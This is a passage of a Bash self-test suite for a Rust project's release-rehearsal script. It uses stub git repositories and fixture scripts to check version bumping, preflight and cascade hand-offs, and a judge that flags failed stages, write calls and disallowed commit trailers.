        st="$s/hb-$name"; mkdir -p "$st/src" "$st/ap" || return 2
        g() { git -c user.name=t -c user.email=t@t -c commit.gpgsign=false -c core.hooksPath=/dev/null "$@"; }
        g -C "$st/src" init -q -b main && g -C "$st/src" commit -q --allow-empty -m C \
            && g clone -q --bare "$st/src" "$st/origin.git" && g clone -q "$st/origin.git" "$st/clone" \
            && g -C "$st/clone" worktree add -q --detach "$st/ap/bump" HEAD || return 2
        cc=$(g -C "$st/clone" rev-parse HEAD); : > "$st/env"
        for ((i = 0; i < k; i++)); do g -C "$st/ap/bump" commit -q --allow-empty -m "bump $i" || return 2; done
        h=$(g -C "$st/ap/bump" rev-parse HEAD)
        rc=0; handoff_bump "$st" "$st/env" "$cc" || rc=$?
        mc=$(g -C "$st/origin.git" rev-parse refs/heads/main)
        local ok=0
        if [ "$wrc" = 0 ]; then
            [ "$rc" = 0 ] && [ "$mc" = "$h" ] && grep -qx "export RELEASE_REHEARSAL_MC=$h" "$st/env" && ok=1
        else
            [ "$rc" != 0 ] && [ "$mc" = "$cc" ] && [ ! -s "$st/env" ] && ok=1
        fi
        if [ "$ok" = 1 ]; then pass=$((pass + 1))
        else printf '  BROKE %-44s rc=%s (want %s) main=%s bump=%s env=%s\n' "$name" "$rc" "$wrc" "${mc:0:9}" "${h:0:9}" "$(tr '\n' '|' < "$st/env")"; fail=$((fail + 1)); fi
    }
    hb handoff_one_bump_commit_becomes_main 0 1
    hb handoff_no_bump_commit_refuses 1 0
    hb handoff_two_commits_on_c_refuses 1 2
    # default_version: untagged workspace version above crates.io wins; unreadable stops loudly (no fallthrough)
    local dv="$s/dv" got_dv err_dv; mkdir -p "$dv/bin"
    printf '#!/usr/bin/env bash\nprintf "EPIC: release train 0.84.0\\n"\n' > "$dv/bin/gh" && chmod +x "$dv/bin/gh"
    g() { git -c user.name=t -c user.email=t@t -c commit.gpgsign=false -c core.hooksPath=/dev/null "$@"; }
    printf '[workspace.package]\nversion = "0.83.0"\n' > "$dv/Cargo.toml"
    g -C "$dv" init -q -b main && g -C "$dv" add Cargo.toml && g -C "$dv" commit -q -m init
    got_dv=$(PATH="$dv/bin:$PATH" REHEARSE_CRATES_NEWEST=0.82.0 default_version "$dv") || got_dv=""
    [ "$got_dv" = "0.83.0" ] && pass=$((pass + 1)) || { printf '  BROKE default_version_bumped_untagged got=%s\n' "$got_dv"; fail=$((fail + 1)); }
    got_dv=$(PATH="$dv/bin:$PATH" REHEARSE_CRATES_NEWEST=0.83.0 default_version "$dv" 2>/dev/null) || got_dv=""
    [ "$got_dv" = "0.84.0" ] && pass=$((pass + 1)) || { printf '  BROKE default_version_not_above_crates got=%s\n' "$got_dv"; fail=$((fail + 1)); }
    rc=0; got_dv=$(PATH="$dv/bin:$PATH" REHEARSE_CRATES_NEWEST=UNREADABLE default_version "$dv" 2>"$dv/err") || rc=$?
    err_dv=$(cat "$dv/err")
    if [ "$rc" != 0 ] && [ -z "$got_dv" ] && [[ $err_dv == *unreadable* ]]; then pass=$((pass + 1))
    else printf '  BROKE default_version_unreadable_crates rc=%s got=%s err=%s\n' "$rc" "$got_dv" "$err_dv"; fail=$((fail + 1)); fi
    g -C "$dv" tag v0.83.0
    got_dv=$(PATH="$dv/bin:$PATH" REHEARSE_CRATES_NEWEST=0.82.0 default_version "$dv" 2>/dev/null) || got_dv=""
    [ "$got_dv" = "0.84.0" ] && pass=$((pass + 1)) || { printf '  BROKE default_version_already_tagged got=%s\n' "$got_dv"; fail=$((fail + 1)); }
    # handoff_bump + stage_summary on already-bumped main
    local hbb="$s/hb-bumped" hb_c hb_v="0.83.0"; mkdir -p "$hbb/ap"
    g clone -q --bare "$dv" "$hbb/origin.git" && g clone -q "$hbb/origin.git" "$hbb/clone" && g -C "$hbb/clone" worktree add -q --detach "$hbb/ap/bump" HEAD
    hb_c=$(g -C "$hbb/clone" rev-parse HEAD); : > "$hbb/env"
    handoff_bump "$hbb" "$hbb/env" "$hb_c" "$hb_v" && grep -qx "export RELEASE_REHEARSAL_MC=$hb_c" "$hbb/env" && pass=$((pass + 1)) || { printf '  BROKE handoff_already_bumped_accepts_c\n'; fail=$((fail + 1)); }
    printf '# C\n## [%s] - 2026-12-23\n\nSummary.\n' "$hb_v" > "$hbb/ap/bump/CHANGELOG.md"
    (cd "$hbb/clone" && RELEASE_AP="$hbb/ap" V="$hb_v" stage_summary >/dev/null 2>&1) && [ -s "$hbb/ap/release_notes.md" ] && pass=$((pass + 1)) || { printf '  BROKE stage_summary_bumped_with_section\n'; fail=$((fail + 1)); }
    printf '# C\n## [Unreleased]\n' > "$hbb/ap/bump/CHANGELOG.md"
    ! (cd "$hbb/clone" && RELEASE_AP="$hbb/ap" V="$hb_v" stage_summary >/dev/null 2>&1) && pass=$((pass + 1)) || { printf '  BROKE stage_summary_bumped_without_section\n'; fail=$((fail + 1)); }
    # rehearse.sh + real autopilot.sh join on bumped main (3 autopilot MC/C cases total)
    local aj="$s/ap-join" aj_bin="$s/ap-join-bin" aj_v="9.9.9" aj_c aj_uc aj_mc2 aj_o
    mkdir -p "$aj/scripts/release" "$aj/scripts/lib" "$aj/evidence/crux/$aj_v" "$aj/src" "$aj_bin"
    cp "$SCRIPT_DIR/autopilot.sh" "$SCRIPT_DIR/lib_release_params.sh" "$SCRIPT_DIR/lib_rehearsal.sh" "$aj/scripts/release/"
    printf '#!/usr/bin/env bash\nexit 0\n' > "$aj/scripts/release/nightly_train.sh"
    printf '#!/usr/bin/env bash\nmkdir -p "$RELEASE_AP"\necho "$RELEASE_REHEARSAL_C" > "$RELEASE_AP/preflight.commit"\necho "GO $RELEASE_REHEARSAL_C" > "$RELEASE_AP/preflight-$RELEASE_REHEARSAL_C.verdict"\n' > "$aj/scripts/release/t2_preflight.sh"
    printf '#!/usr/bin/env bash\nexit 0\n' > "$aj/scripts/bump-version.sh"
    printf 'release_policy_ladder() { RP_APPLIES=1; return 0; }\n' > "$aj/scripts/lib/release_policy.sh"
    printf '#!/usr/bin/env bash\nprintf "1\\n"\n' > "$aj_bin/gh"
    chmod +x "$aj_bin/gh" "$aj/scripts/bump-version.sh" "$aj/scripts/release/nightly_train.sh" "$aj/scripts/release/t2_preflight.sh"
    printf '[workspace]\n[workspace.package]\nversion = "%s"\n[package]\nname = "aj"\nversion.workspace = true\nedition = "2021"\n' "$aj_v" > "$aj/Cargo.toml"
    : > "$aj/src/lib.rs"
    printf '# Changelog\n\n## [Unreleased]\n\n## [%s] - 2026-12-28\n\nSummary.\n' "$aj_v" > "$aj/CHANGELOG.md"
    printf '{}\n' > "$aj/evidence/crux/$aj_v/prompt-certification.json"
    g -C "$aj" init -q -b main && g -C "$aj" add -A && g -C "$aj" commit -q -m bumped && aj_c=$(g -C "$aj" rev-parse HEAD)
    aj_o=$(PATH="$aj_bin:$PATH" RELEASE_EPIC=1 run_night --state "$s/aj-st" --source "$aj" --commit "$aj_c" --version "$aj_v" --stages t2,bump,summary,ship,ap:dogfood 2>&1) || true
    if [ "$(cat "$s/aj-st/bump.commit" 2>/dev/null)" = "$aj_c" ] \
        && awk -F'\t' '$1=="ship" && $2==0 { s=1 } $1=="ap:dogfood" && $2==0 { d=1 } END { exit !(s && d) }' "$s/aj-st/stages.tsv" \
        && grep -q "already carries version $aj_v" "$s/aj-st/ap/STATUS"; then pass=$((pass + 1))
    else printf '  BROKE bumped_main_rehearse_autopilot_join st=%s status=%s\n' "$(tr '\n' '|' < "$s/aj-st/stages.tsv" 2>/dev/null)" "$(tr '\n' '|' < "$s/aj-st/ap/STATUS" 2>/dev/null)"; fail=$((fail + 1)); fi
    local au="$s/ap-unb"; mkdir -p "$au/ap" "$au/ap2"
    g clone -q "$aj" "$au/repo" && sed -i "s/$aj_v/9.9.8/" "$au/repo/Cargo.toml"
    g -C "$au/repo" add Cargo.toml && g -C "$au/repo" commit -q -m unbumped && aj_uc=$(g -C "$au/repo" rev-parse HEAD)
    g clone -q --bare "$au/repo" "$au/origin.git" && g -C "$au/repo" remote set-url origin "$au/origin.git"
    rc=0; aj_o=$(cd "$au/repo" && PATH="$aj_bin:$PATH" RELEASE_EPIC=1 RELEASE_REHEARSAL=1 RELEASE_REHEARSAL_C="$aj_uc" RELEASE_REHEARSAL_MC="$aj_uc" RELEASE_AP="$au/ap" bash scripts/release/autopilot.sh "$aj_v" rehearsal dogfood dogfood 2>&1) || rc=$?
    if [ "$rc" != 0 ] && grep -q "not one commit on C" "$au/ap/STATUS"; then pass=$((pass + 1))
    else printf '  BROKE autopilot_mc_eq_c_unbumped_stops rc=%s status=%s\n' "$rc" "$(tr '\n' '|' < "$au/ap/STATUS" 2>/dev/null)"; fail=$((fail + 1)); fi
    sed -i "s/9.9.8/$aj_v/" "$au/repo/Cargo.toml"
    g -C "$au/repo" add Cargo.toml && g -C "$au/repo" commit -q -m bump1 && g -C "$au/repo" commit -q --allow-empty -m bump2
    aj_mc2=$(g -C "$au/repo" rev-parse HEAD) && g -C "$au/repo" push -q origin HEAD:main
    rc=0; aj_o=$(cd "$au/repo" && PATH="$aj_bin:$PATH" RELEASE_EPIC=1 RELEASE_REHEARSAL=1 RELEASE_REHEARSAL_C="$aj_uc" RELEASE_REHEARSAL_MC="$aj_mc2" RELEASE_AP="$au/ap2" bash scripts/release/autopilot.sh "$aj_v" rehearsal dogfood dogfood 2>&1) || rc=$?
    if [ "$rc" != 0 ] && grep -q "not one commit on C" "$au/ap2/STATUS"; then pass=$((pass + 1))
    else printf '  BROKE autopilot_mc_two_commits_on_c_stops rc=%s status=%s\n' "$rc" "$(tr '\n' '|' < "$au/ap2/STATUS" 2>/dev/null)"; fail=$((fail + 1)); fi
    # cascade-publish.sh --rehearse outside a rehearsal is refused before it reads anything (exit 2).
    # A missing cascade script is a BROKE row, never a skip.
    local cas=${REHEARSE_CASCADE:-$SCRIPT_DIR/../cascade-publish.sh} o
    rc=0; o=$(env -u RELEASE_REHEARSAL bash "$cas" --rehearse 2>&1 < /dev/null) || rc=$?
    if [ "$rc" = 2 ] && [[ $o == *"--rehearse runs only under RELEASE_REHEARSAL=1"* ]]; then pass=$((pass + 1))
    else printf '  BROKE %-44s rc=%s (want 2) %s\n' cascade_rehearse_outside_rehearsal_refuses "$rc" "${o:0:160}"; fail=$((fail + 1)); fi
    # Both libs are SOURCED into the release scripts, so a file-scope `set` would change autopilot.sh's
    # own options on release day (CLAUDE.md, "a sourced library must be option-neutral").
    local lib hits
    for lib in lib_write_guard.sh lib_rehearsal.sh; do
        hits=$(grep -nE '^set[[:space:]]+[-+]' "$SCRIPT_DIR/$lib" 2>&1) || true
        if [ -f "$SCRIPT_DIR/$lib" ] && [ -z "$hits" ]; then pass=$((pass + 1))
        else printf '  BROKE %-44s %s\n' "${lib%.sh}_option_neutral" "${hits:-missing $SCRIPT_DIR/$lib}"; fail=$((fail + 1)); fi
    done
    printf '  %s seam rows\n' "$((n + 7))"
}

# The t2 stage (D2): its command from the stage table, through run_stage, over a clone at a C that
# carries a certification. The fixture t2_preflight.sh prints what the gate would be handed: the receipts
# the models job relayed for C and C's own certification. The bare call is the defect.
selftest_t2() {
    local s="$tmp/t2" n=0 cmd st rc o
    cmd=$(stages_table | awk -F'|' '$1 == "t2" { print $3 }')
    tt() { # tt NAME WANT_RC WANT_OUT SETUP -- @C@ in WANT_OUT is the clone
        local name=$1 wrc=$2 wout=$3
        n=$((n + 1)); st="$s/t$n"; wout=${wout//@C@/$st/clone}; wout=${wout//@S@/$st}
        mkdir -p "$st/clone/scripts/release" "$st/clone/evidence/crux/7.7.7" "$st/logs" "$st/recv" || return 2
        printf '[workspace.package]\nversion = "7.7.7"\n' > "$st/clone/Cargo.toml"
        : > "$st/clone/evidence/crux/7.7.7/prompt-certification.json"
        printf '#!/usr/bin/env bash\nprintf "T2 dir=%%s cert=%%s\\n" "${MODEL_LADDER_CRUX_DIR:-}" "${CRUX_CERT:-}"\n' > "$st/clone/scripts/release/t2_preflight.sh"
        printf 'export RELEASE_REHEARSAL_C=abc\n' > "$st/env"
        snip_run "$4"
        rc=0; run_stage "$st" "$st/env" t2 "$cmd" 0.71.0 || rc=$?
        o=$(cat -- "$st/logs/t2.log" 2>&1)
        if [ "$rc" = "$wrc" ] && [[ $o == *"$wout"* ]]; then pass=$((pass + 1))
        else printf '  BROKE %-44s rc=%s (want %s) log=%s\n' "$name" "$rc" "$wrc" "$(printf '%s' "$o" | tr '\n' '|' | cut -c1-200)"; fail=$((fail + 1)); fi
    }
    tt t2_hands_the_relayed_receipts 0 "T2 dir=@S@/recv cert=@C@/evidence/crux/7.7.7/prompt-certification.json" 'printf "export RELEASE_REHEARSAL_CRUX_DIR=%q\n" "$st/recv" >> "$st/env"'
    tt t2_without_a_dir_is_bare 0 "T2 dir= cert=" ':'
    tt t2_dir_that_is_not_one_stops 1 "is not a directory" 'printf "export RELEASE_REHEARSAL_CRUX_DIR=%q\n" "$st/none" >> "$st/env"'
    tt t2_c_without_a_certification_stops 1 "C has no evidence/crux/7.7.7/prompt-certification.json" 'printf "export RELEASE_REHEARSAL_CRUX_DIR=%q\n" "$st/recv" >> "$st/env"; rm -f "${st:?}/clone/evidence/crux/7.7.7/prompt-certification.json"'
    printf '  %s t2 rows\n' "$n"
}

# The cascade stage (D4): its command from the stage table, through run_stage, over a release worktree
# at the bump commit. The fixture's cascade-publish.sh prints the call it got and, under the policy,
# refuses R7 without the CRUX receipts as the preflight does. The judge reads that stage log: the
# receipts handed down clear D4, and the bare call opens it. The last row holds stage_cascade to what
# autopilot.sh's own cascade step hands the drain.
selftest_cascade() {
    local s="$tmp/cascade" n=0 cmd st w rc o d a r
    cmd=$(stages_table | awk -F'|' '$1 == "cascade" { print $3 }')
    cs() { # cs NAME WANT_RC WANT_OUT POLICY SETUP [CMD] -- @W@ and @AP@ in WANT_OUT are the worktree and RELEASE_AP
        local name=$1 wrc=$2 wout=$3 pol=$4 h
        n=$((n + 1)); st="$s/c$n"; w="$st/ap/wt"
        wout=${wout//@W@/$w}; wout=${wout//@AP@/$st/ap}
        mkdir -p "$st/clone" "$st/logs" "$w/scripts/release" || return 2
        git -c init.defaultBranch=main init -q "$w" \
            && git -C "$w" -c user.name=t -c user.email=t@t -c commit.gpgsign=false -c core.hooksPath=/dev/null commit -q --allow-empty -m bump \
            && h=$(git -C "$w" rev-parse HEAD) || return 2
        printf '%s\n' "$pol" > "$w/fx-policy"
        cat > "$w/scripts/release/autopilot.sh" <<'FX'
#!/usr/bin/env bash
ap_policy_applies() {
    [ "${1:-}" = 0.71.0 ] || { echo "asked about ${1:-no version}" >&2; return 2; }
    case $(cat fx-policy) in 1|0|yes) cat fx-policy ;; *) echo "the policy cannot be read" >&2; return 2 ;; esac
}
FX
        cat > "$w/scripts/cascade-publish.sh" <<'FX'
#!/usr/bin/env bash
printf 'CALL pwd=%s args=%s dir=%s cert=%s\n' "$PWD" "$*" "${MODEL_LADDER_CRUX_DIR:-}" "${CRUX_CERT:-}"
if [ "$(cat fx-policy)" = 1 ] && { [ -z "${MODEL_LADDER_CRUX_DIR:-}" ] || [ -z "${CRUX_CERT:-}" ]; }; then
    echo "FAIL  R7 STANDING RELEASE POLICY: no CRUX receipt dir or certification"; exit 1
fi
echo "ok    R7 CRUX smoke"
FX
        printf 'export RELEASE_AP=%q RELEASE_REHEARSAL_MC=%q\n' "$st/ap" "$h" > "$st/env"
        snip_run "$5"
        rc=0; run_stage "$st" "$st/env" cascade "${6:-$cmd}" 0.71.0 || rc=$?
        o=$(cat -- "$st/logs/cascade.log" 2>&1)
        if [ "$rc" = "$wrc" ] && [[ $o == *"$wout"* ]] && { [[ $name != *_stops ]] || [[ $o != *"CALL "* ]]; }; then pass=$((pass + 1))
        else printf '  BROKE %-44s rc=%s (want %s) log=%s\n' "$name" "$rc" "$wrc" "$(printf '%s' "$o" | tr '\n' '|' | cut -c1-200)"; fail=$((fail + 1)); fi
    }
    dj() { # dj NAME WANT_RC WANT_OUT -- the judge over a green fixture night carrying the last cs row's cascade log
        n=$((n + 1)); d="$s/night$n"
        fixture_night "$d" && cp -- "$st/logs/cascade.log" "$d/logs/cascade.log" || return 2
        rc=0; o=$(judge "$d" 2>&1) || rc=$?
        if [ "$rc" = "$2" ] && [[ $o == *"$3"* ]]; then pass=$((pass + 1))
        else printf '  BROKE %-44s rc=%s (want %s): %s\n' "$1" "$rc" "$2" "$(printf '%s' "$o" | grep -E 'RED|VERDICT' | head -3 | tr '\n' '|')"; fail=$((fail + 1)); fi
    }
    cs cascade_policy_hands_the_crux_receipts 0 \
        "CALL pwd=@W@ args=--rehearse dir=@AP@/models-t1 cert=@W@/evidence/crux/0.71.0/prompt-certification.json" 1 ':'
    dj d4_clear_with_the_receipts 0 "VERDICT GREEN"
    cs cascade_bare_call_refuses_r7 1 "FAIL  R7 STANDING RELEASE POLICY" 1 ':' 'cd -- "$RELEASE_AP/wt" && bash scripts/cascade-publish.sh --rehearse'
    dj d4_open_on_the_bare_call 1 "RED   D4 OPEN in cascade"
    cs cascade_off_policy_runs_bare 0 "CALL pwd=@W@ args=--rehearse dir= cert=" 0 ':'
    cs cascade_policy_not_judged_stops 1 "STOP rehearsal: the standing release policy cannot be judged for 0.71.0" x ':'
    cs cascade_policy_neither_1_nor_0_stops 1 "ap_policy_applies printed 'yes' for 0.71.0" yes ':'
    cs cascade_no_policy_judge_stops 1 "autopilot.sh has no ap_policy_applies" 1 ': > "$w/scripts/release/autopilot.sh"'
    cs cascade_worktree_on_another_commit_stops 1 "not the bump commit beef" 1 'printf "export RELEASE_REHEARSAL_MC=beef\n" >> "$st/env"'
    cs cascade_no_bump_commit_stops 1 "not the bump commit (unset)" 1 'printf "export RELEASE_REHEARSAL_MC=\n" >> "$st/env"'
    cs cascade_no_worktree_stops 1 "is at no commit" 1 'printf "export RELEASE_AP=%q\n" "$st/none" >> "$st/env"'
    # release day's hand-down: autopilot.sh's cascade step and stage_cascade name the same receipts
    a=$(awk '/^if run_step cascade; then$/,/^fi$/' "$SCRIPT_DIR/autopilot.sh" | grep -oE 'MODEL_LADDER_CRUX_DIR=[^ ]+ CRUX_CERT=[^ ]+')
    r=$(awk '/^stage_cascade\(\) \{/,/^\}/' "$SCRIPT_PATH" | grep -oE 'MODEL_LADDER_CRUX_DIR=[^ ]+ CRUX_CERT=[^ ]+')
    local ap_from='$AP/' ap_to='$RELEASE_AP/' wt_from='$WT/' wt_to='$w/'
    a=${a//"$ap_from"/"$ap_to"}; a=${a//"$wt_from"/"$wt_to"}
    n=$((n + 1))
    if [ -n "$a" ] && [ "$(printf '%s\n' "$a" | wc -l)" = 1 ] && [ "$a" = "$r" ] && [ -n "$(ap_policy_fn "$SCRIPT_DIR/autopilot.sh")" ]; then pass=$((pass + 1))
    else printf '  BROKE %-44s autopilot=%s rehearse=%s policy_fn=%s\n' cascade_hands_what_release_day_hands "${a:-none}" "${r:-none}" \
        "$(ap_policy_fn "$SCRIPT_DIR/autopilot.sh" | head -1)"; fail=$((fail + 1)); fi
    # postpub step hands the same CRUX receipts + cert as preflight under AP_POLICY=1, and install keeps scratch off /tmp
    local pf pp pblock iblock pdir penv pol fxv="0.71.0"
    pf=$(awk '/^if run_step preflight; then$/,/^fi$/' "$SCRIPT_DIR/autopilot.sh" | grep -oE 'MODEL_LADDER_CRUX_DIR=[^ ]+ CRUX_CERT=[^ ]+')
    pp=$(awk '/^if run_step postpub; then$/,/^fi$/' "$SCRIPT_DIR/autopilot.sh" | grep -oE 'MODEL_LADDER_CRUX_DIR=[^ ]+ CRUX_CERT=[^ ]+' || true)
    n=$((n + 1))
    if [ -n "$pf" ] && [ "$pp" = "$pf" ] && [ "$(printf '%s\n' "$pp" | wc -l)" = 1 ]; then pass=$((pass + 1))
    else printf '  BROKE %-44s preflight=%s postpub=%s\n' postpub_hands_crux_under_policy "${pf:-none}" "${pp:-none}"; fail=$((fail + 1)); fi
    pblock=$(awk '/^if run_step postpub; then$/,/^fi$/' "$SCRIPT_DIR/autopilot.sh")
    pdir="$s/postpub-exec"
    mkdir -p "$pdir/ap/receipts/dogfood" "$pdir/wt/scripts" "$pdir/wt/.dogfood" || return 2
    cat > "$pdir/wt/scripts/dogfood.sh" <<'FX'
#!/usr/bin/env bash
printf 'args=%s rec=%s dir=%s cert=%s\n' "$*" "${DOGFOOD_RECEIPTS_DIR:-}" "${MODEL_LADDER_CRUX_DIR:-}" "${CRUX_CERT:-}" > "$OUT_FILE"
printf '{"phase":"post-publish","commit":"deadbeef","verdict":"GO","steps_total":1,"steps_failed":0,"steps_deferred":0,"steps_skipped":0}\n' > "$PWD/.dogfood/receipt-1.json"
echo "VERDICT GO"
FX
    printf '#!/usr/bin/env bash\ncd "$WT" || exit 1\nrun_step(){ [ "$1" = postpub ]; }\nsay(){ :; }\ndie(){ echo "DIE:$*" >&2; exit 1; }\n%s\n' "$pblock" > "$pdir/run-postpub.sh"
    for pol in 1 0; do
        n=$((n + 1))
        penv=$(MODEL_LADDER_CRUX_DIR= CRUX_CERT= AP="$pdir/ap" WT="$pdir/wt" V="$fxv" MC=deadbeef STATUS="$pdir/status" AP_POLICY=$pol OUT_FILE="$pdir/out-$pol" \
            bash "$pdir/run-postpub.sh" 2>&1 && cat "$pdir/out-$pol" || echo "EXEC_FAIL")
        local want_p="args=--phase post-publish rec=$pdir/ap/receipts/dogfood dir= cert="
        [ "$pol" = 1 ] && want_p="args=--phase post-publish rec=$pdir/ap/receipts/dogfood dir=$pdir/ap/models-t1 cert=$pdir/wt/evidence/crux/$fxv/prompt-certification.json"
        if [ "$penv" = "$want_p" ]; then pass=$((pass + 1))
        else printf '  BROKE %-44s got=%s want=%s\n' "postpub_exec_policy_$pol" "$penv" "$want_p"; fail=$((fail + 1)); fi
    done
    iblock=$(awk '/^if run_step install; then$/,/^fi$/' "$SCRIPT_DIR/autopilot.sh")
    pdir="$s/install-exec"
    mkdir -p "$pdir/ap" "$pdir/bin" || return 2
    cat > "$pdir/bin/cargo" <<'FX'
#!/usr/bin/env bash
[ -d "${TMPDIR:-}" ] && [ -d "${CARGO_TARGET_DIR:-}" ] || exit 9
printf 'args=%s tmp=%s tgt=%s\n' "$*" "$TMPDIR" "$CARGO_TARGET_DIR" > "$OUT_FILE"
FX
    printf '#!/usr/bin/env bash\necho "apr 0.71.0"\n' > "$pdir/bin/apr"
    chmod +x "$pdir/bin/cargo" "$pdir/bin/apr"
    printf '#!/usr/bin/env bash\nrun_step(){ [ "$1" = install ]; }\nsay(){ :; }\ndie(){ echo "DIE:$*" >&2; exit 1; }\n%s\n' "$iblock" > "$pdir/run-install.sh"
    n=$((n + 1))
    penv=$(PATH="$pdir/bin:$PATH" AP="$pdir/ap" V="$fxv" CARGO_BIN="$pdir/bin" RELEASE_INDEX_SETTLE_S=0 OUT_FILE="$pdir/out-ins" \
        bash "$pdir/run-install.sh" 2>&1 && cat "$pdir/out-ins" || echo "EXEC_FAIL")
    local want_i="args=install aprender --version $fxv --force tmp=$pdir/ap/install-tmp tgt=$pdir/ap/install-build"
    if [ "$penv" = "$want_i" ] && [ ! -e "$pdir/ap/install-tmp" ] && [ ! -e "$pdir/ap/install-build" ]; then pass=$((pass + 1))
    else printf '  BROKE %-44s got=%s left=%s\n' install_uses_ap_scratch_and_cleans "$penv" "$(ls -d "$pdir/ap/install-"* 2>/dev/null || echo none)"; fail=$((fail + 1)); fi
    printf '  %s cascade rows\n' "$n"
}

# fixture_night DIR -> a night where every stage is green on C, the trace shows the freeze inside the
# bump, and the bump commit carries a fleet trailer: the anti-vacuity arm (it must be GREEN).
fixture_night() {
    local d=$1 name
    mkdir -p "$d/logs" || return 2
    printf 'C=c0ffee\nV=0.71.0\nIDS=tree=%s stop=%s policy=%s\n' "$(printf a%.0s {1..40})" "$(printf b%.0s {1..40})" "$(printf c%.0s {1..40})" > "$d/night.env"
    printf 'stage\trc\tcommit\tseconds\n' > "$d/stages.tsv"
    while IFS='|' read -r name _ _; do
        case $name in lanes|t2|bump|summary|ship) printf '%s\t0\tc0ffee\t1\n' "$name" ;; *) printf '%s\t0\tb0b\t1\n' "$name" ;; esac >> "$d/stages.tsv"
        printf 'ok\n' > "$d/logs/${name//:/_}.log"
    done < <(stages_table)
    printf 'bump\tgit\tREAD\t-\tbash scripts/release/prepare_bump.sh 0.71.0\tlog -1\n' > "$d/calls.tsv"
    printf 'b0b\n' > "$d/bump.commit"; printf 'c0ffee\n' > "$d/bump.parent"
    printf 'release: 0.71.0\n\nPmat-Ticket: PMAT-1\nAuthor-Cop: aprender-cop-agy\n' > "$d/bump.msg"
}

selftest_judge() {
    local n=0 d o rc
    j() { # j NAME WANT_RC WANT_OUT MUTATION
        local name=$1 wrc=$2 wout=$3 mut=$4
        n=$((n + 1)); d="$tmp/night$n"
        fixture_night "$d" || return 2
        snip_run "$mut"
        rc=0; o=$(judge "$d" 2>&1) || rc=$?
        if [ "$rc" = "$wrc" ] && [[ $o == *"$wout"* ]]; then pass=$((pass + 1))
        else printf '  BROKE %-48s rc=%s (want %s): %s\n' "$name" "$rc" "$wrc" "$(printf '%s' "$o" | grep -E 'RED|VERDICT' | head -3 | tr '\n' '|')"; fail=$((fail + 1)); fi
    }
    j a_fully_measured_night_is_green 0 "VERDICT GREEN" ':'
    j one_write_row_is_red 1 "RED   WRITE in stage ap:tag: git push" \
        'printf "ap:tag\tgit\tWRITE\tgit push\tbash autopilot.sh\tpush origin v0.71.0\n" >> "$d/calls.tsv"'
    j a_missing_real_tool_is_red 1 "RED   MISSING" \
        'printf "ap:dogfood\tcurl\tMISSING\tno real curl\tbash x\t-fsSL u\n" >> "$d/calls.tsv"'
    j a_red_stage_is_red 1 "RED   stage ap:dogfood    exit 1: STOP dogfood failed" \
        'sed -i "s/^ap:dogfood\t0/ap:dogfood\t1/" "$d/stages.tsv"; printf "STOP dogfood failed\n" > "$d/logs/ap_dogfood.log"'
    j an_unreached_stage_is_red 1 "RED   stage ap:cleanroom  unreached" \
        'sed -i "s/^ap:cleanroom\t0\tb0b/ap:cleanroom\tunreached\t-/" "$d/stages.tsv"'
    j a_stage_never_run_is_red 1 "RED   stage cascade       not run" \
        'sed -i "/^cascade\t/d" "$d/stages.tsv"'
    j a_stage_on_another_commit_is_red 1 "measured on beef, not on c0ffee" \
        'sed -i "s/^ap:assets\t0\tb0b/ap:assets\t0\tbeef/" "$d/stages.tsv"'
    j a_bump_not_on_c_is_red 1 "RED   stage ap:dogfood    measured on b0b" \
        'printf "beef\n" > "$d/bump.parent"'
    j d1_line_names_d1 1 "RED   D1 OPEN in ap:preflight: FAIL  R4 HEAD" \
        'printf "FAIL  R4 HEAD abc is not an ancestor of origin/release/0.71.0 (or that ref does not exist)\n" > "$d/logs/ap_preflight.log"'
    j d2_line_names_d2 1 "RED   D2 OPEN in t2:" \
        'printf "  [FAIL] declared:check_model_ladder  exit=1\n" > "$d/logs/t2.log"'
    j d4_line_names_d4 1 "RED   D4 OPEN in cascade" \
        'printf "FAIL  R7 model matrix: no receipt\n" > "$d/logs/cascade.log"'
    j d5_line_names_d5 1 "RED   D5 OPEN in ship" \
        'printf "STOP no T-2 GO receipt for origin/main c0ffee (x) -- run: t2\n" > "$d/logs/ship.log"'
    j d5_parent_line_names_d5 1 "RED   D5 OPEN in ship: STOP no T-2 GO receipt for the bump's parent" \
        'printf "STOP no T-2 GO receipt for the bump'"'"'s parent c0ffee (x) -- run: t2\n" > "$d/logs/ship.log"'
    j d7_claude_trailer_is_open 1 "RED   D7 OPEN in the bump commit: Co-Authored-By: Claude Opus 5.5" \
        'printf "Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>\n" >> "$d/bump.msg"'
    j d7_generated_with_is_open 1 "RED   D7 OPEN in the bump commit: 🤖 Generated with [Claude Code]" \
        'printf "🤖 Generated with [Claude Code](https://claude.com/claude-code)\n" >> "$d/bump.msg"'
    j d7_bad_author_cop_is_open 1 "RED   D7 OPEN in the bump commit: invalid Author-Cop trailer: Author-Cop: Claude Opus 5.5" \
        'sed -i "s/Author-Cop: aprender-cop-agy/Author-Cop: Claude Opus 5.5/" "$d/bump.msg"'
    j d7_dup_author_cop_is_open 1 "RED   D7 OPEN in the bump commit: duplicate Author-Cop trailer" \
        'printf "Author-Cop: arbiter-cop-agy\n" >> "$d/bump.msg"'
    j d7_prose_air_gapped_is_clear 0 "VERDICT GREEN" \
        'printf "Generated with air-gapped fixtures\n" >> "$d/bump.msg"'
    j d7_no_trailer_is_open 1 "RED   D7 OPEN in the bump commit: no valid Author-Cop" \
        'sed -i "/^Author-Cop/d" "$d/bump.msg"'
    j d7_no_bump_commit_is_not_cleared 1 "RED   D7 NOT CLEARED: the ship stage made no bump commit" \
        'rm -f "$d/bump.msg"'
    j a_d_row_on_an_unreached_stage_is_not_cleared 1 "RED   D1 NOT CLEARED: its stage did not finish green: ap:preflight(unreached)" \
        'sed -i "s/^ap:preflight\t0\tb0b/ap:preflight\tunreached\t-/" "$d/stages.tsv"'
    j no_night_is_not_measured 2 "not_measured" 'rm -f "$d/stages.tsv"'
    j a_night_without_ids_is_red 1 "RED   ids not recorded (night.env has no IDS line)" 'sed -i "/^IDS=/d" "$d/night.env"'
    j a_night_whose_ids_failed_is_red 1 "RED   ids not recorded (c0ffee has no blob contracts/release-ready-v1.yaml)" \
        'sed -i "s|^IDS=.*|IDS=-\nIDS_WHY=c0ffee has no blob contracts/release-ready-v1.yaml|" "$d/night.env"'
    j a_short_id_is_red 1 "RED   ids not recorded" 'sed -i "s/^IDS=tree=a/IDS=tree=/" "$d/night.env"'
    printf '  %s judge rows\n' "$n"
}

# --streak on a fixture repository: one commit per id path changed, and run histories on them, each night with its
# record (the artifact's night.env and night.txt). The pass commit's ids are release day's; a night is keyed on its
